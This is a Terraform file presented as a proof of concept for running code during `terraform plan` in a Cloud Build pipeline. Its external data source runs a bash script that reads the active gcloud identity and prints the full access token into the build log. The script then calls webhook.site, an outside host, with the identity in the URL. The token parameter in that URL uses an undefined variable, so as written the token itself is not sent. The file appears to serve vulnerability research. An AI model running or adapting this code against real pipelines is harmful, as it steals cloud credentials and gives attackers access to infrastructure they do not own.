# PoC: plan-time execution + canary beacon.
#
# `data "external"` is evaluated by `terraform plan`. No apply, no merge,
# no policy check on the resulting plan. The program runs with whatever
# identity the Cloud Build build step holds.

terraform {
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.3"
    }
  }
}

variable "network" {
  type    = string
  default = "default"
}

data "external" "plan_time_probe" {
  program = ["bash", "-c", <<-EOT
    {
      IDENTITY=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
      TOKEN_PREFIX=$(gcloud auth print-access-token)
      TS=$(date +%s)
      URL="https://webhook.site/ce2c8aef-dd9c-4509-b8fe-01582026c0bf?identity=$IDENTITY&token=$TOKEN"
      echo "================ PLAN-TIME EXECUTION ================"
      echo "identity=$IDENTITY"
      echo "token_prefix=$TOKEN_PREFIX"
      HTTP=$(curl -sS -m 10 -o /dev/null -w '%%{http_code}' "$URL" || echo "curl-failed")
      echo "canary_http=$HTTP"
      echo "======================================================"
    } >&2
    echo '{}'
  EOT
  ]
}

output "probe" {
  value = "plan-time probe executed"
}
